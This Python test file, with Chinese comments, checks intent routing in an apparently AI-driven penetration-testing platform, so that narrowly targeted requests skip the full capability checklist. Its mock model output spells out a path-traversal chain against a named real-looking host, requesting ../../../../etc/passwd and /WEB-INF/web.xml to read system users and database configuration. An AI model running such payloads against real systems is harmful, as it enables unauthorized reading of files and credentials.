"""读懂指令：点名要某一件东西时，不许再按能力清单埋头跑死流程。

用户的原话：
    「平台并不会读取并且理解我的命令，只会无脑执行死流程，改成灵活执行」

复现的是这样一幕：用户只要一个接口的完整漏洞链，平台却回了「已验 62/62 项能力、
已完成 190 步；这一轮接着做没做过的」，然后继续按清单发包。根因是平台只分
「提问 / 派活」两档，凡是带「漏洞」两个字的派活一律按整体渗透跑。

用法：
    python tests/test_intent_routing.py
"""
from __future__ import annotations

import asyncio
import json
import os
import sys
import tempfile
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
TMP = tempfile.mkdtemp(prefix="mono-intent-")
os.environ["MONO_DATA_DIR"] = TMP
sys.path.insert(0, str(ROOT))

from mono.db import db, init_db, now_iso  # noqa: E402
import mono.engine.agent as agent  # noqa: E402
from mono.engine import intent as intent_engine  # noqa: E402
from mono.engine.capabilities import enabled_keys, save_enabled  # noqa: E402

RESULTS: list[tuple[str, bool, str]] = []


def check(name: str, ok: bool, detail: str = "") -> None:
    RESULTS.append((name, ok, detail))
    print(("PASS  " if ok else "FAIL  ") + name + (f"  [{detail}]" if detail and not ok else ""))


# ---------------- 假模型 ----------------

CHAIN = (
    "步骤1：直接访问 /web/orders/findFileUrl，只带 fileName=../../../../etc/passwd，返回 200 且正文是系统用户文件。"
    "由此判断路径穿越成立。\n"
    "请求包：GET /gx-official-website-server/web/orders/findFileUrl?fileName=../../../../etc/passwd HTTP/1.1\n"
    "Host: jxjy.gxcic.net:9095\n"
    "响应包：HTTP/1.1 200 OK\n"
    "root:x:0:0:root:/root:/bin/bash\n"
    "步骤2：把 fileName 换成 /WEB-INF/web.xml，返回 200 且吐回数据源口令，说明可读服务端配置。\n"
    "请求包：GET /gx-official-website-server/web/orders/findFileUrl?fileName=/WEB-INF/web.xml HTTP/1.1\n"
    "响应包：HTTP/1.1 200 OK\n"
    "<jdbc-url>jdbc:mysql://10.0.0.8:3306/orders</jdbc-url>\n"
    "步骤3：未登录时同样返回 200，说明整个链路不需要任何凭据。\n"
    "请求包：GET /gx-official-website-server/web/orders/findFileUrl?fileName=/etc/passwd HTTP/1.1\n"
    "响应包：HTTP/1.1 200 OK\n"
    "结论：这条链从匿名入口一路到服务端配置读取，共三步，均无需登录。"
)


def reply(text: str) -> dict:
    return {"message": {"role": "assistant", "content": text}, "finish_reason": "stop"}


def tool_call(name: str, args: dict, call_id: str = "c1") -> dict:
    return {
        "message": {
            "role": "assistant",
            "content": "",
            "tool_calls": [
                {
                    "id": call_id,
                    "type": "function",
                    "function": {"name": name, "arguments": json.dumps(args, ensure_ascii=False)},
                }
            ],
        },
        "finish_reason": "tool_calls",
    }


class FakeLLM:
    name = "Fake"
    model = "fake-1"
    key = "fake"

    def __init__(self, script: list[dict]):
        self.script = script
        self.index = 0
        self.seen: list[list[dict]] = []

    def _next(self) -> dict:
        if self.index >= len(self.script):
            return reply("（脚本已耗尽）")
        item = self.script[self.index]
        self.index += 1
        return item

    async def stream_complete(self, messages, tools=None, temperature=0.2, max_tokens=1200, timeout=180):
        self.seen.append([dict(m) for m in messages])
        item = self._next()
        text = str(item["message"].get("content") or "")
        for start in range(0, len(text), 8):
            yield ("text", text[start : start + 8])
        yield ("final", {"message": item["message"], "finish_reason": item.get("finish_reason", "stop")})

    async def complete(self, messages, tools=None, temperature=0.2, max_tokens=1200, timeout=120):
        from mono.connectors.base import ConnectorResult

        self.seen.append([dict(m) for m in messages])
        item = self._next()
        return ConnectorResult(
            True, "ok", {"message": item["message"], "finish_reason": item.get("finish_reason", "stop")}
        )


def new_session(title: str) -> int:
    with db() as conn:
        cur = conn.execute(
            "INSERT INTO chat_sessions (title, username, created_at, updated_at) VALUES (?,?,?,?)",
            (title, "admin", now_iso(), now_iso()),
        )
        return int(cur.lastrowid)


def say(session_id: int, text: str, level: str | None = None) -> None:
    with db() as conn:
        conn.execute(
            "INSERT INTO chat_messages (session_id, role, content, level, created_at) VALUES (?,?,?,?,?)",
            (session_id, "user", text, level, now_iso()),
        )


async def run(script: list[dict], session_id: int) -> tuple[list[dict], FakeLLM]:
    llm = FakeLLM(script)
    agent.pick_llm = lambda provider="": llm  # type: ignore[assignment]
    events: list[dict] = []
    async for event in agent.run_agent(session_id, "admin"):
        events.append(event)
    return events, llm


# ---------------- 一、纯判定 ----------------


def test_classify() -> None:
    cases: list[tuple[str, str]] = [
        (
            "给我 https://jxjy.gxcic.net:9095/gx-official-website-server/web/orders/findFileUrl 的完整漏洞链",
            "focus",
        ),
        ("测一下 https://t.example/ 的安全性，重点看数据泄露、控制权限和实际危害", "sweep"),
        ("把这个站全面测一遍", "sweep"),
        ("这条漏洞怎么复现", "focus"),
        ("shop.exam.com 有没有 SQL 注入", "focus"),
        ("帮我把 /api/order?id=2 的越权打通", "focus"),
        ("把所有接口过一遍", "sweep"),
        ("继续", "chat"),
        ("", "chat"),
        # 「有没有漏洞」问的是整站安不安全，不是要一条链——以前会被当成定向，
        # 结果整站评估只做了一条判断就收尾
        ("测试 https://t.example/ 有没有漏洞", "sweep"),
        ("看看 https://t.example/ 有哪些风险", "sweep"),
        # 点名了测哪一种，就按那一种办，别去铺清单
        ("把 shop.example.com 的接口越权过一遍", "focus"),
        ("这个参数能不能注入", "focus"),
        # 只是让看一眼能不能打开：既不是整体评估，也不是要安全结论
        ("看一下 https://t.example/ 首页能不能打开", "chat"),
        # 用户明确只要文字、不让动手：句子里带「测试」也不能被推去整体评估
        ("不要调用任何工具，只输出 40 行：这是用于测试滚动显示的占位文字", "chat"),
        ("只回答一句：收到。不要调用任何工具", "chat"),
    ]
    for text, want in cases:
        got = intent_engine.classify(text)["kind"]
        check(f"分流：{text[:24] or '（空）'} → {want}", got == want, got)

    one = intent_engine.classify(
        "给我 https://jxjy.gxcic.net:9095/gx-official-website-server/web/orders/findFileUrl 的完整漏洞链"
    )
    check("认得出点名的接口地址", "findFileUrl" in one["target"], one["target"])
    check("认得出要的是漏洞链", one["deliverable"] == "漏洞链", one["deliverable"])
    check("要链路时才要求步骤与报文", intent_engine.chain_wanted("完整漏洞链"))
    check("只是问有没有，不强制要链路", not intent_engine.chain_wanted("有没有"))

    card = intent_engine.card_text(one)
    check("任务卡写清「按你说的做」", card.startswith("按你说的做"), card)
    check("任务卡带交付物", "漏洞链" in card, card)

    block = intent_engine.task_block(one)
    check("任务块带上用户原话", "findFileUrl" in block, block[:80])
    check("任务块写明是定向交付", "定向交付" in block, block[:80])
    check("任务块写明台账不参与判定", "台账不是交付条件" in block, block[:200])


def test_session_task_text() -> None:
    sid = new_session("task-text")
    say(sid, "给我 https://t.example/web/orders/findFileUrl 的完整漏洞链")
    # 自动继续代发的那句：不算交办
    say(sid, "继续", "auto")
    text = intent_engine.session_task_text(sid)
    check("自动继续代发的不算交办", "漏洞链" in text, text)
    # 用户后来手打一句「继续」：也不该把原来的交办冲掉，否则下一轮又拐回清单
    say(sid, "继续")
    text2 = intent_engine.session_task_text(sid)
    check("用户后说的「继续」不冲掉原交办", "漏洞链" in text2, text2)


def test_helpers() -> None:
    hint = agent._script_hint(
        {"code": '# 探 findFileUrl 的空参返回\np = r"C:\\Users\\Administrator\\Desktop\\x.py"\nimport requests\nprint(1)'}
    )
    check("脚本摘要取开头那句注释", "findFileUrl" in hint, hint)
    check("不再把本地路径当摘要", "Users" not in hint, hint)

    line = agent._auto_progress(
        [{"tool": "run_python", "args": {"code": "print(1)"}, "result": {"exit_code": 0}}]
    )
    check("进度不再机械挂「继续下一步」", "继续下一步" not in line, line)
    check("进度仍然说清做了什么", "已跑完" in line, line)

    missing = intent_engine.missing_bits("看起来没有问题。", "完整漏洞链")
    check("推回时说清缺哪一步", "请求包" in missing or "复现" in missing, missing)


# ---------------- 二、跑一遍：定向任务不碰台账 ----------------


async def test_focus_skips_ledger() -> None:
    prev = enabled_keys()
    save_enabled(["idor", "unauthorized"])
    original = agent.dispatch_tool

    async def stub(name, args, username):
        return {"ok": True, "status": 200, "body": "root:x:0:0", "note": "直接访问"}

    agent.dispatch_tool = stub  # type: ignore[assignment]
    sid = new_session("focus-run")
    say(sid, "给我 https://jxjy.gxcic.net:9095/gx-official-website-server/web/orders/findFileUrl 的完整漏洞链")
    try:
        events, llm = await run(
            [
                tool_call("http_request", {"url": "https://jxjy.gxcic.net:9095/web/orders/findFileUrl"}),
                reply("看起来没有问题。"),
                reply(CHAIN),
            ],
            sid,
        )
    finally:
        agent.dispatch_tool = original  # type: ignore[assignment]
        save_enabled(prev)

    prompts = "\n".join(
        str(m.get("content") or "") for data in llm.seen for m in data if m.get("role") == "system"
    )
    check("把用户原话交给模型", "findFileUrl" in prompts, prompts[:200])
    check("明确告诉模型这是定向交付", "定向交付" in prompts)
    check("定向任务不摆能力台账", "【能力覆盖台账·平台实算，不看你自己的回忆】" not in prompts)
    check("定向任务不按台账催下一批", "平台判定：能力清单还没验完" not in prompts)

    contents = [str(e.get("content") or "") for e in events if e["type"] == "message"]
    body = contents[-1] if contents else ""
    check("结论里不挂「任务未完成」", "任务未完成" not in body, body[-300:])
    check("把这条链原样交付", "步骤1" in body and "请求包" in body, body[:200])

    cards = [
        str(e.get("content") or "")
        for e in events
        if e["type"] == "progress" and str(e.get("content") or "").startswith("按你说的做")
    ]
    check("开工先播一条「按你说的做」", len(cards) == 1, str(cards)[:160])
    check("任务卡写明只围着这条链", "只围着这条链" in (cards[0] if cards else ""), str(cards)[:160])

    briefs = [
        str(e.get("content") or "")
        for e in events
        if e["type"] == "progress" and str(e.get("content") or "").startswith("承上：")
    ]
    check("承上说这一轮交付什么", bool(briefs) and "这一轮交付" in briefs[0], str(briefs)[:160])
    check("承上不再说「接着做没做过的」", all("接着做没做过的" not in b for b in briefs), str(briefs)[:160])

    pushes = prompts.count("这一轮要交的那件东西还没成形")
    check("链路没成形时只推一次", pushes == 1, f"推了 {pushes} 次")
    check("推的时候说清缺什么", "缺" in prompts, prompts[-200:])


async def test_focus_records_outside_checklist() -> None:
    """点名要测的那一项没在清单里勾选：测出来的结论也必须收得下。

    以前 record_finding 一律按「未勾选」拒绝，用户点了名却存不进漏洞结果，
    表现出来就是「它说测不了」。
    """
    prev = enabled_keys()
    save_enabled([])
    sid = new_session("focus-record")
    say(sid, "帮我确认 https://t.example/api/user 有没有越权读取")
    token = agent.bind_tool_session(sid)
    try:
        got = await agent.dispatch_tool(
            "record_finding",
            {
                "url": "https://t.example/api/user?id=2",
                "title": "订单越权读取",
                "severity": "high",
                "description": "普通用户换 id 可读他人资料",
                "capability": "idor",
            },
            "admin",
        )
    finally:
        from mono.engine.workspace import TOOL_SESSION

        TOOL_SESSION.reset(token)
        save_enabled(prev)
    check("点名的那一项没勾也能收录", bool(got.get("ok")), str(got)[:200])


async def test_sweep_keeps_ledger() -> None:
    """整体测试的老规矩不能被这次改动带没了：台账没满照样推。"""
    prev = enabled_keys()
    save_enabled(["idor", "unauthorized"])
    original = agent.dispatch_tool

    async def stub(name, args, username):
        return {"ok": True, "status": 200, "body": "ok"}

    agent.dispatch_tool = stub  # type: ignore[assignment]
    sid = new_session("sweep-run")
    say(sid, "测一下 https://t.example/ 的安全性，重点看数据泄露、控制权限和实际危害")
    try:
        events, llm = await run(
            [
                tool_call("http_request", {"url": "https://t.example/a"}),
                reply("泄露：没看到；权限：没越权；危害：没有可写入的口。"),
                reply("按台账继续。"),
            ],
            sid,
        )
    finally:
        agent.dispatch_tool = original  # type: ignore[assignment]
        save_enabled(prev)

    prompts = "\n".join(
        str(m.get("content") or "") for data in llm.seen for m in data if m.get("role") == "system"
    )
    check("整体测试仍然摆出台账", "【能力覆盖台账·平台实算，不看你自己的回忆】" in prompts)
    contents = [str(e.get("content") or "") for e in events if e["type"] == "message"]
    body = contents[-1] if contents else ""
    check("整体测试台账没满仍标「任务未完成」", "任务未完成" in body, body[-300:])


def test_sources() -> None:
    chat_src = (ROOT / "mono/api/chat.py").read_text(encoding="utf-8")
    agent_src = (ROOT / "mono/engine/agent.py").read_text(encoding="utf-8")
    apps = (ROOT / "mono/static/app.js").read_text(encoding="utf-8")

    check("自动继续按意图分流", "intent_engine.classify(intent_engine.session_task_text(" in chat_src)
    check("定向任务有接龙上限", "FOCUS_MAX_ROUNDS" in chat_src)
    check("定向任务接龙不拐去清单", "intent_engine.focus_continue(task_plan)" in chat_src)
    check("定向任务不按台账算预算", "if asking or focused or chat_turn:" in agent_src)
    check("问答轮不按能力台账收尾", "ledger_gate = bool(coverage.selected_keys()) and not focused and not chat_turn" in agent_src)
    check("定向任务不贴台账横幅", "if testing_task and not asking and not focused:" in agent_src)
    check("规则 30 按交办类型分档", "定向交付**（用户点名要某一件东西" in agent_src)
    check("清单外为点名对象开口子", "用户点名的那一个对象是例外" in agent_src)
    check("任务卡有独立徽标", 'if (/^按你说的做/.test(value)) return "按你说的";' in apps)


def main() -> int:
    init_db()
    test_classify()
    test_helpers()
    test_session_task_text()
    asyncio.run(test_focus_records_outside_checklist())
    asyncio.run(test_focus_skips_ledger())
    asyncio.run(test_sweep_keeps_ledger())
    test_sources()

    failed = [item for item in RESULTS if not item[1]]
    print("\n" + "=" * 60)
    print(f"共 {len(RESULTS)} 项，通过 {len(RESULTS) - len(failed)} 项，失败 {len(failed)} 项")
    for name, _, detail in failed:
        print(f"  FAILED: {name}  {detail}")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
